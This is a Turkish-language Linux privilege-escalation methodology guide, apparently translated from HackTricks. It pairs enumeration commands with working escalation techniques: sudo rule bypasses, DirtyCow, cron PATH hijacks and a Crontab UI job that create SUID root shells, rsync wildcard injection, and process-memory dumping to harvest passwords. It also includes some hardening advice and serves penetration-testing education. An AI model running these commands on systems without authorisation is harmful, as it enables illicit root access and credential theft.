# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux Yetki Yükseltme

{{#include ../../../banners/hacktricks-training.md}}

Daha geniş bir arka plan ve geçmişteki keşif iş akışları için kaynaklarda listelenen g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation ve linux-private-i kaynaklarını inceleyin.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Sistem Bilgileri

### <span class="translation-source-anchor" id="os-info"></span>İşletim sistemi bilgileri

Çalışan işletim sistemi hakkında bilgi edinerek başlayalım

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Yol

**`PATH` değişkenindeki herhangi bir klasör için yazma izniniz** varsa bazı kitaplıkları veya ikili dosyaları ele geçirebilirsiniz:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Ortam bilgileri

Ortam değişkenlerinde ilginç bilgiler, parolalar veya API anahtarları var mı?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Çekirdek açıkları

Çekirdek sürümünü ve ayrıcalıkları yükseltmek için kullanılabilecek bir açık olup olmadığını kontrol edin

[Kernel/LPE/CVE bölümü](../../main-system-information/kernel-lpe-cves/README.md), yerel ayrıcalık yükseltme vakalarını ve Binary Exploitation'daki ayrıntılı Linux çekirdeği yazılarına bağlantıları bir araya getirir. Bir vaka çalışmasını denemeden önce etkilenen derlemeyi ve yapılandırmayı doğrulayın.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

İyi bir savunmasız çekirdek listesi ve önceden **derlenmiş açıkları** şurada bulabilirsiniz: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) ve [exploitdb açıkları](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
**Derlenmiş açıkları** bulabileceğiniz diğer siteler: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Bu web sitesindeki tüm savunmasız çekirdek sürümlerini çıkarmak için şunu çalıştırabilirsiniz:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Çekirdek açıklarını aramaya yardımcı olabilecek araçlar:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (kurban sistemde çalıştırın, yalnızca 2.x çekirdeğe yönelik açıkları denetler)

Her zaman **çekirdek sürümünü Google'da arayın**; belki çekirdek sürümünüz bir çekirdek açığının açıklamasında geçiyordur ve böylece bu açığın geçerli olduğundan emin olabilirsiniz.

Ek çekirdek istismarı teknikleri:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Linux Yetki Yükseltme - Linux Çekirdeği <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo sürümü

Şu kaynaklarda yer alan savunmasız sudo sürümlerine göre:

```bash
searchsploit sudo
```

sudo sürümünün bu grep kullanılarak savunmasız olup olmadığını kontrol edebilirsiniz.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### <span class="translation-source-anchor" id="sudo--1917p1"></span>Sudo < 1.9.17p1 sürümü

Upstream sudo **1.9.14 ile 1.9.17 arasındaki sürümlerde** , ayrıcalıksız yerel kullanıcıların sudo `/etc/nsswitch.conf` dosyasını kullanıcı denetimindeki bir dizinden yüklediğinde `--chroot` seçeneği aracılığıyla root ayrıcalıklarına yükselmesine olanak tanır; upstream bu sorunu **1.9.17p1** sürümünde düzeltti. `sudo -V` yalnızca `PATH` üzerinden seçilen ikili dosyayı bildirdiğinden, ilgili yollardaki root sahipli ve setuid biti etkin tüm sudo yürütülebilir dosyalarını kontrol edin. Dağıtım paketleri, upstream sürüm dizesini değiştirmeden düzeltmeyi geriye taşıyabilir; bu nedenle satıcı paketinin durumunu da doğrulayın. [sudo bakım sorumlusunun güvenlik duyurusuna](https://www.openwall.com/lists/oss-security/2025/06/30/3) bakın.<sup>[[28]](#references)[[29]](#references)</sup>

Bu [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot), söz konusu [güvenlik açığından](https://nvd.nist.gov/vuln/detail/CVE-2025-32463) yararlanmak içindir. Exploit'i çalıştırmadan önce `sudo` sürümünüzün savunmasız olduğundan ve `chroot` özelliğini desteklediğinden emin olun.  

Daha fazla bilgi için orijinal [güvenlik açığı duyurusuna](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/) bakın.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Sudo ana makine tabanlı kurallarını atlatma (CVE-2025-32462)

Upstream sudo **1.8.8 ile 1.9.17 arasındaki sürümlerde** , ana makine tabanlı sudoers kurallarını `sudo -h <host>` üzerinden alınan **kullanıcının sağladığı ana makine adını** kullanarak değerlendirebilir; bu ad **gerçek ana makine adı** yerine kullanılır. Upstream bu sorunu **1.9.17p1** sürümünde düzeltti. Kullanıcının seçilen ana makinede eşleşen bir sudoers girdisi yine de bulunmalıdır. Satıcıların geriye taşıdığı düzeltmeleri ve alternatif sudo ikili dosyalarını, yerel politikanın yanı sıra inceleyin. [sudo bakım sorumlusunun güvenlik duyurusuna](https://www.openwall.com/lists/oss-security/2025/06/30/2) bakın.<sup>[[29]](#references)</sup>

Requirements:
- Savunmasız sudo sürümü
- Ana makineye özgü sudoers kuralları (ana makine geçerli ana makine adı veya `ALL` değil)

Örnek sudoers kalıbı:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

İzin verilen ana makinenin kimliğine bürünerek exploit gerçekleştirin:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Seçilen adın çözümlenmesi takılıyorsa, bu adın ana makinede nasıl çözümlendiğini doğrulayın. Bir adın günlükte veya yapılandırma dosyasında görünmesi, tek başına o adın çözümlenebilir olduğu anlamına gelmez; `/etc/hosts` dosyasını değiştirmek de normalde ayrıcalıklı yazma erişimi gerektirir.

#### <span class="translation-source-anchor" id="sudo--v1828"></span>sudo < v1.8.28 sürümü

Bu [upstream Runas UID atlatma açığı](https://ubuntu.com/security/CVE-2019-14287), root hariç `ALL` kullanıcıları adına komut çalıştırmaya izin veren etkin bir sudo kuralı gerektirir; örneğin `(ALL, !root) /bin/bash`. Arayan kullanıcının, varsa kimlik doğrulama şartı da dâhil olmak üzere, bu kuralı kullanma izni de olmalıdır. Yüklü paketin güvenlik duyurusunu kontrol edin: satıcılar, görüntülenen upstream sürümü hâlâ 1.8.28'in altında olan sürümlere düzeltmeyi geriye taşıdı. Tek başına bir `!root` kuralı veya eski sürüm, sistemin bu açıktan etkilendiğini doğrulamaz. Pasif keşif sırasında ayrıcalıklı bir komutu test etmeyin.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesg imza doğrulaması başarısız oldu

Bu güvenlik açığından nasıl yararlanılabileceğine dair bir **örnek** için HTB'nin **smasher2 makinesine** göz atın

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Daha fazla sistem keşfi

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Olası savunmaları araştırın

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SElinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Konteynerden Kaçış

Bir konteynerin içindeyseniz, aşağıdaki konteyner güvenliği bölümüyle başlayın ve ardından çalışma zamanına özgü kötüye kullanım sayfalarına geçin:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Sürücüler

**Nelerin bağlanıp nelerin bağlantısının kesildiğini**, nerede ve neden olduklarını kontrol edin. Bağlantısı kesilmiş bir şey varsa, onu bağlamayı deneyip özel bilgileri kontrol edebilirsiniz

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Yararlı yazılımlar

Yararlı ikili dosyaları araştırın

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Ayrıca **herhangi bir derleyicinin yüklü olup olmadığını** kontrol edin. Bu, bir çekirdek açığından yararlanmanız gerektiğinde işe yarar; çünkü açığı kullanacağınız makinede (veya benzer bir makinede) derlemeniz önerilir

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Yüklü Güvenlik Açığı Bulunan Yazılımlar

**Yüklü paketlerin ve hizmetlerin sürümlerini** kontrol edin. Örneğin, ayrıcalıkları yükseltmek için kötüye kullanılabilecek eski bir Nagios sürümü olabilir…\
Daha şüpheli yüklü yazılımların sürümünü elle kontrol etmeniz önerilir.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Makineye SSH erişiminiz varsa, makinede yüklü güncel olmayan ve güvenlik açığı bulunan yazılımları kontrol etmek için **openVAS** da kullanabilirsiniz.

> [!NOTE] > _Bu komutların çoğu işe yaramayacak pek çok bilgi göstereceğini unutmayın; bu nedenle, yüklü yazılım sürümlerinin bilinen açıklardan etkilenip etkilenmediğini kontrol eden OpenVAS veya benzeri uygulamaları kullanmanız önerilir_

## <span class="translation-source-anchor" id="processes"></span>İşlemler

**Hangi işlemlerin** yürütüldüğüne bakın ve herhangi bir işlemin **olması gerekenden daha fazla ayrıcalığa** sahip olup olmadığını kontrol edin (örneğin, root tarafından çalıştırılan bir Tomcat?)

```bash
ps aux
ps -ef
top -n 1
```

Çalışan olası [**electron/cef/chromium hata ayıklayıcılarını** mutlaka kontrol edin; ayrıcalıkları yükseltmek için bunları kötüye kullanabilirsiniz](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** , işlemin komut satırındaki `--inspect` parametresini kontrol ederek bunları tespit eder.\
Ayrıca **süreç ikilileri üzerindeki izinlerinizi kontrol edin**; belki bir başkasının dosyasının üzerine yazabilirsiniz.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Kullanıcılar arası üst-alt süreç zincirleri

Üst sürecinden **farklı bir kullanıcı** altında çalışan bir alt süreç otomatik olarak kötü amaçlı değildir, ancak yararlı bir **inceleme sinyalidir**. Bazı geçişler beklenen durumlardır (`root` kullanıcısının bir hizmet kullanıcısı için süreç başlatması, oturum açma yöneticilerinin oturum süreçleri oluşturması), ancak olağandışı zincirler sarmalayıcıları, hata ayıklama yardımcılarını, kalıcılığı veya zayıf çalışma zamanı güven sınırlarını ortaya çıkarabilir.

Hızlı inceleme:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Şaşırtıcı bir zincirle karşılaşırsanız üst sürecin komut satırını ve davranışını etkileyen tüm dosyaları (`config`, `EnvironmentFile`, yardımcı betikler, çalışma dizini, yazılabilir bağımsız değişkenler) inceleyin. Gerçek ayrıcalık yükseltme senaryolarının birkaçında alt sürecin kendisi yazılabilir değildi, ancak **üst süreç tarafından denetlenen yapılandırma** veya yardımcı zincir yazılabilirdi.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Silinmiş yürütülebilir dosyalar ve açık dosyalar

Çalışma zamanı yapıtlarına çoğu zaman **silindikten sonra** da erişilebilir. Bu, hem ayrıcalık yükseltme hem de hassas dosyaları hâlihazırda açık tutan bir süreçten kanıt kurtarma açısından kullanışlıdır.

Silinmiş yürütülebilir dosyaları kontrol edin:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

`/proc/<PID>/exe` `(deleted)` değerini gösteriyorsa süreç eski ikili dosya görüntüsünü hâlâ bellekten çalıştırıyordur. Bu, araştırmaya değer güçlü bir işarettir; çünkü:

- kaldırılan yürütülebilir dosya ilginç dizeler veya kimlik bilgileri içerebilir
- çalışan süreç hâlâ yararlı dosya tanımlayıcılarını açığa çıkarabilir
- silinmiş ayrıcalıklı bir ikili dosya, yakın zamanda kurcalama veya temizleme girişimi olduğuna işaret edebilir

Silinmiş-açık dosyaları genel olarak toplayın:

```bash
lsof +L1
```

İlginç bir tanımlayıcı bulursanız doğrudan kurtarın:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Bu, özellikle bir süreç silinmiş bir gizli dosyayı, betiği, veritabanı dışa aktarımını veya işaretçi dosyasını hâlâ açık tuttuğunda çok değerlidir.

### <span class="translation-source-anchor" id="process-monitoring"></span>Süreç izleme

Süreçleri izlemek için [**pspy**](https://github.com/DominicBreuker/pspy) gibi araçlar kullanabilirsiniz. Bu, sık sık çalıştırılan veya belirli koşullar karşılandığında çalıştırılan güvenlik açığı bulunan süreçleri belirlemek için çok yararlı olabilir.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>sudo altında Linux ProcMon

[Linux için ProcMon](https://github.com/microsoft/ProcMon-for-Linux), seçili süreçleri ve sistem çağrılarını izleyebilir ve SQLite biçiminde bir iz kaydedebilir. `sudo -l` sınırsız, root yetkileriyle çalışabilen bir `procmon` komutuna izin veriyorsa başka bir kullanıcının süreç girdisini veya çıktısını gözlemleyip gözlemleyemeyeceğini değerlendirin. Bu izin yalnızca inceleme için bir ipucudur: izleyici desteği, geçerli politika ve uygun bir sürecin etkinliği de önem taşır. İz dosyaları gizli bilgiler içerebilir; bu nedenle yetkili dışa aktarımları dikkatle inceleyin ve ilgisiz süreçlerden veri toplamaktan kaçının.

### <span class="translation-source-anchor" id="process-memory"></span>Süreç belleği

Bazı sunucu hizmetleri **kimlik bilgilerini bellekte düz metin olarak saklar**.\
Diğer kullanıcılara ait süreçlerin belleğini okumak için genellikle **root ayrıcalıkları** gerekir; bu nedenle bu yöntem, genellikle zaten root olduğunuzda ve daha fazla kimlik bilgisi keşfetmek istediğinizde işe yarar.\
Ancak **sıradan bir kullanıcı olarak sahibi olduğunuz süreçlerin belleğini okuyabileceğinizi** unutmayın.

> [!WARNING]
> Günümüzde çoğu makinede **ptrace'in varsayılan olarak engellendiğini** unutmayın; bu, ayrıcalıksız kullanıcınıza ait diğer süreçlerin dökümünü alamayacağınız anlamına gelir.
>
> _**/proc/sys/kernel/yama/ptrace_scope**_ dosyası ptrace erişilebilirliğini denetler:
>
> - **kernel.yama.ptrace_scope = 0**: Aynı uid'ye sahip oldukları sürece tüm süreçlerde hata ayıklanabilir. ptrace'in çalışma biçimi geleneksel olarak böyleydi.
> - **kernel.yama.ptrace_scope = 1**: Yalnızca üst süreçte hata ayıklanabilir.
> - **kernel.yama.ptrace_scope = 2**: CAP_SYS_PTRACE yeteneği gerektirdiğinden ptrace'i yalnızca yönetici kullanabilir.
> - **kernel.yama.ptrace_scope = 3**: ptrace ile hiçbir süreç izlenemez. Bu ayar etkinleştirildikten sonra ptrace'i yeniden kullanabilmek için sistemi yeniden başlatmak gerekir.

Bir parola kasasının kilidini kısa süreliğine açan aynı UID'ye sahip bir süreç, ayrı bir kimlik bilgisi sınırı oluşturabilir. İzlemeye izin verildiğinde, etkin ve dökümü alınabilir bir süreç, şifrelenmiş kasa dosyasının kendisi korumalı kalmasına rağmen, giriş sistem çağrıları veya belleği aracılığıyla kasa parolasını açığa çıkarabilir. `ptrace_scope=0` tek başına yeterli değildir: eşleşen kimlik bilgileri, hedefin döküm alınabilir durumda olması, diğer Linux güvenlik modülleri ve sürecin yaşam süresi de önemlidir. Bir kasa kaydının Unix root oturum açma bilgisine dönüşüp dönüşmediği ayrıca kimlik bilgilerinin yeniden kullanımı açısından kontrol edilmelidir. Rutin listeleme, girdi yakalamak veya gizli bilgileri yazdırmak yerine ilkeyi ve olası süreç ya da kasa yollarını bildirmelidir. [Çekirdeğin Yama belgelerine](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) ve [ptrace erişim denetimlerine](https://man7.org/linux/man-pages/man2/ptrace.2.html) bakın.

#### GDB

Örneğin bir FTP hizmetinin belleğine erişiminiz varsa, yığın belleğini alıp kimlik bilgilerini içinde arayabilirsiniz.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB betiği

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps ve /proc/$pid/mem

Belirli bir süreç kimliği için **maps, belleğin o sürecin sanal adres alanı içinde nasıl eşlendiğini** gösterir; ayrıca **eşlenen her bölgenin izinlerini** de gösterir. **mem** sözde dosyası **sürecin belleğinin kendisine erişim sağlar**. **maps** dosyasından hangi **bellek bölgelerinin okunabilir** olduğunu ve bunların ofsetlerini öğreniriz. Bu bilgileri kullanarak **mem dosyasında ilgili konuma gidip okunabilir tüm bölgeleri** bir dosyaya dökeriz.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem`, sistemin sanal belleğine değil, **fiziksel** belleğine erişim sağlar. Çekirdeğin sanal adres alanına /dev/kmem kullanılarak erişilebilir.\
Genellikle `/dev/mem` dosyasını yalnızca **root** ve **kmem** grubu okuyabilir.

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>Linux için ProcDump

ProcDump, Windows için Sysinternals araç paketindeki klasik ProcDump aracının Linux için yeniden tasarlanmış sürümüdür. [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux) adresinden edinebilirsiniz.

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Araçlar

Bir işlemin belleğini dökmek için şunu kullanabilirsiniz:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_root gereksinimini manuel olarak kaldırabilir ve size ait işlemin belleğini dökebilirsiniz.
- [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) içindeki A.5 betiği (root gerekir)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>İşlem belleğindeki kimlik bilgileri

#### <span class="translation-source-anchor" id="manual-example"></span>Elle örnek

Kimlik doğrulayıcı işleminin çalıştığını görürseniz:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

İşlemin belleğini dökebilir (işlem belleğini dökmenin farklı yolları için önceki bölümlere bakın) ve bellekte kimlik bilgilerini arayabilirsiniz:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

[**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) aracı, **bellekteki düz metin kimlik bilgilerini** ve bazı **bilinen dosyalardaki** kimlik bilgilerini çalar. Düzgün çalışması için root ayrıcalıkları gerekir.

| Özellik                                           | İşlem adı         |
| ------------------------------------------------- | -------------------- |
| GDM parolası (Kali Masaüstü, Debian Masaüstü)       | gdm-password         |
| Gnome Anahtarlık (Ubuntu Masaüstü, ArchLinux Masaüstü) | gnome-keyring-daemon |
| LightDM (Ubuntu Masaüstü)                          | lightdm              |
| VSFTPd (Etkin FTP bağlantıları)                   | vsftpd               |
| Apache2 (Etkin HTTP Temel Kimlik Doğrulama Oturumları)         | apache2              |
| OpenSSH (Etkin SSH Oturumları - Sudo Kullanımı)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Arama Regex'leri/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Zamanlanmış/Cron işleri

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) root olarak çalışıyor – web tabanlı zamanlayıcı ayrıcalık yükseltmesi

Bir web “Crontab UI” paneli (alseambusher/crontab-ui) root olarak çalışıyor ve yalnızca loopback'e bağlıysa, yine de SSH yerel bağlantı noktası yönlendirmesiyle panele erişebilir ve ayrıcalıkları yükseltmek için yetkili bir iş oluşturabilirsiniz.<sup>[[1]](#references)[[4]](#references)</sup>

Tipik zincir
- Loopback'e özel bağlantı noktasını (ör. 127.0.0.1:8000) ve Temel Kimlik Doğrulama alanını `ss -ntlp` / `curl -v localhost:8000` ile keşfedin
- Kimlik bilgilerini operasyonel kalıntılarda bulun:
  - `zip -P <password>` içeren yedekler/betikler
  - `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."` değerlerini açığa çıkaran systemd birimi
- Tünel oluşturun ve oturum açın:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Yüksek ayrıcalıklı bir iş oluşturup hemen çalıştırın (SUID kabuğu bırakır):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Kullanın:
```bash
/tmp/rootshell -p   # root shell
```

Güvenliği Sıkılaştırma
- Crontab UI'yi root olarak çalıştırmayın; özel bir kullanıcı ve asgari izinlerle sınırlandırın
- Localhost'a bağlayın ve erişimi ayrıca güvenlik duvarı/VPN üzerinden kısıtlayın; parolaları yeniden kullanmayın
- Gizli bilgileri birim dosyalarına gömmekten kaçının; gizli bilgi depoları veya yalnızca root'un okuyabildiği EnvironmentFile kullanın
- İsteğe bağlı iş yürütmeleri için denetimi/günlük kaydını etkinleştirin

Zamanlanmış işlerden herhangi birinin savunmasız olup olmadığını kontrol edin. Belki root tarafından çalıştırılan bir betikten yararlanabilirsiniz (joker karakter açığı mı var? root'un kullandığı dosyaları değiştirebilir misiniz? sembolik bağlantı kullanabilir misiniz? root'un kullandığı dizinde belirli dosyalar oluşturabilir misiniz?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

`run-parts` kullanılıyorsa, hangi adların gerçekten çalıştırılacağını kontrol edin:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Bu, yanlış pozitifleri önler. Yazılabilir bir periyodik dizin, yalnızca yük dosyanızın adı yerel `run-parts` kurallarıyla eşleşiyorsa işe yarar.

### <span class="translation-source-anchor" id="cron-path"></span>Cron yolu

Örneğin, _/etc/crontab_ içinde PATH'i bulabilirsiniz: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_"user" kullanıcısının /home/user üzerinde yazma izinleri olduğuna dikkat edin_)

Bu crontab içinde root kullanıcısı yolu ayarlamadan bir komut veya betik çalıştırmaya çalışırsa. Örneğin: _\* \* \* \* root overwrite.sh_\
Ardından şunu kullanarak root kabuğu elde edebilirsiniz:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Joker karakter kullanan bir betikle Cron (Joker Karakter Enjeksiyonu)

Bir betik root tarafından yürütülüyorsa ve bir komutun içinde “\*” varsa, bunu beklenmedik şeyler yapmak için (ör. yetki yükseltme) istismar edebilirsiniz. Örnek:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Joker karakterin önünde bir yol varsa, örneğin** _**/some/path/\***_ **, güvenlik açığı oluşturmaz (** _./\*_ **için de geçerli).**

Joker karakterleri kullanarak istismar etmeye yönelik daha fazla numara için şu sayfayı okuyun:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Cron günlük ayrıştırıcılarında Bash aritmetik genişletme enjeksiyonu

Bash aritmetiği, güvenilmeyen metni bir ifade olarak yorumlayabilir. Etkilenen Bash bağlamlarında, bu ifadenin içindeki bir dizi alt indisi komut ikamesini çalıştırabilir. Ayrıcalıklı bir cron/ayrıştırıcı, saldırganın denetimindeki günlük metnini böyle bir aritmetik karşılaştırmaya yerleştirirse, ikame ayrıştırıcının kimliğiyle çalışabilir.<sup>[[22]](#references)</sup> Bu, kullanılan Bash ifadesine ve sürümüne bağlıdır; genişletilmiş bir değişkendeki yalın `$(...)0` dizgesi, tek başına yeniden değerlendirmeyi güvenilir biçimde göstermez.

